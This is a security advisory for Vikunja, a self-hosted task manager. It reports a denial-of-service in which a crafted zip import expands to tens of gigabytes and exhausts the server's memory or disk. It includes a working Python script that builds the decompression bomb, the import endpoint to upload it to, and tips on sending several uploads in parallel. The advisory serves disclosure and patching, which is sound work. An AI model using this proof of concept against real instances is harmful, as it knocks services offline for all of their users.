---
id: "ghsa-w7jp-mf2v-8342"
title: "GHSA-w7jp-mf2v-8342: Vikunja: Denial of service via decompression bomb in the data import"
aliases:
  - "GHSA-w7jp-mf2v-8342"
  - "CVE-2026-91979"
order: 79738990
ghsa:
  id: "GHSA-w7jp-mf2v-8342"
  severity: "HIGH"
  published: "2026-10-09T20:52:52Z"
  modified: "2026-10-09T20:52:52Z"
  ecosystems:
    - "Go"
  packages:
    - "code.vikunja.io/api"
  cwes:
    - "CWE-400"
    - "CWE-409"
    - "CWE-770"
---

# GHSA-w7jp-mf2v-8342: Vikunja: Denial of service via decompression bomb in the data import

| Field | Value |
| --- | --- |
| Advisory | GHSA-w7jp-mf2v-8342 |
| Aliases | CVE-2026-91979 |
| GitHub severity | HIGH |
| CVSS_V4 | `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N` |
| Weaknesses | [CWE-400](https://cwe.mitre.org/data/definitions/400.html), [CWE-409](https://cwe.mitre.org/data/definitions/409.html), [CWE-770](https://cwe.mitre.org/data/definitions/770.html) |
| Published | 2026-10-09T20:52:52Z |
| Modified | 2026-10-09T20:52:52Z |
| Reviewed by GitHub | 2026-10-09T20:52:52Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Go | code.vikunja.io/api | introduced 0, fixed 2.6.0 | \<= 2.5.0 |

## Details

##### Summary
Vikunja lets you export your data as a zip and import it back. The import doesn't limit how large the archive expands to, how many files it contains, or how much storage one user can consume, and it appears to hold the whole archive in memory while processing it. Because the archive is compressed, a ~20 MB upload made of highly compressible content expands to tens of gigabytes once imported. A single crafted upload is enough to exhaust the server's memory or fill its disk and knock the whole instance offline. It can be repeated or run in parallel, since nothing stops a user from starting several imports at once.

##### Details
The import accepts an archive in the same layout the built-in export produces: a manifest describing projects and tasks, plus the attachment files those tasks reference. Each individual file inside the archive is size-checked, but there's no ceiling on the total uncompressed size or on the number of files, and there's no per-user storage quota anywhere. On top of that, the server seems to buffer every attachment in memory before writing it out, so the peak memory cost is the sum of all decompressed files at once, not one at a time.

Compression is the key factor: a file full of a repeating byte (e.g. zeroes) shrinks by roughly a thousand to one. So an archive that fits under the upload size limit (around 20 MB)
 can describe on the order of a thousand ~20 MB attachments, which the server then expands to tens of gigabytes in RAM and writes to disk. When memory runs out the process is killed; when the disk fills, the instance (and anything else on that host) stops working. Nothing serialises imports, so a user can also fire several in parallel to reach the limit faster.

The fix is to cap the total uncompressed size and the file count per archive, stream each file to disk instead of buffering them all in memory, enforce a per-user storage quota, and refuse a new import while one is already running for that user.

##### PoC
The attacker needs an ordinary account that can use the import feature.

1. Build a zip in the export format containing one project with for example ~200 tasks, each referencing an attachment, and ~200 attachment files, each 18 MB of zero bytes. Filled with zeroes, the whole thing compresses to roughly 4 MB (under the upload limit).
```python
#!/usr/bin/env python3
import argparse, json, os, zipfile

CHUNK = b"\0" * (1024 * 1024)

def build(out, n, size, version):
    tasks = [{"title": f"t{i}", "attachments": [{"file": {"id": i, "name": "a"}}]}
             for i in range(1, n + 1)]
    data = json.dumps([{"title": "bomb", "tasks": tasks, "child_projects": []}]).encode()

    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED, compresslevel=9) as z:
        z.writestr("VERSION", version)
        z.writestr("data.json", data)
        for i in range(1, n + 1):
            with z.open(f"files/{i}", "w") as f:
                for _ in range(size):
                    f.write(CHUNK)

    raw = n * size * 1024**2
    print(f"[+] {out}: {os.path.getsize(out)/1024**2:.2f} MiB "
          f"({raw/1024**3:.1f} GiB uncompressed)")

p = argparse.ArgumentParser()
p.add_argument("-o", "--out", default="bomb.zip")
p.add_argument("-n", "--files", type=int, default=200)
p.add_argument("-s", "--size-mib", type=int, default=18)
p.add_argument("--version", default="v2.5.0")
a = p.parse_args()
build(a.out, a.files, a.size_mib, a.version)
```
3. Upload it to the import endpoint:
```
PUT /api/v1/migration/vikunja-file/migrate
(multipart file upload: the crafted zip)
```
4. Watch the server. Memory climbs into 3.5 GB within seconds and the disk fills with the expanded files. On a typical host the process is OOM-killed or the disk fills, and the instance stops responding for everyone.
Repeat, or send several uploads at once, to reach the limit reliably.

(You can derive the exact archive layout in step 1 by first exporting your own data once and inspecting the zip it hands back.)

##### Impact
Denial of service (availability). One authenticated user, with a single upload, can drive the server into tens of GB of memory and disk usage, killing the process or filling the disk. This takes the whole instance down for every user, and if the disk is shared with other services on the host, those go down too. No admin rights and no victim interaction are required, any account that can import data is enough. Recovery needs an operator to reclaim memory/disk and clear the partially written import.

## References

- WEB: <https://github.com/go-vikunja/vikunja/security/advisories/GHSA-w7jp-mf2v-8342>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-91979>
- WEB: <https://github.com/go-vikunja/vikunja/pull/3688>
- PACKAGE: <https://github.com/go-vikunja/vikunja>
- WEB: <https://github.com/go-vikunja/vikunja/releases/tag/v2.6.0>
- WEB: <https://www.vulncheck.com/advisories/vikunja-before-2.6.0-denial-of-service-via-decompression-bomb>
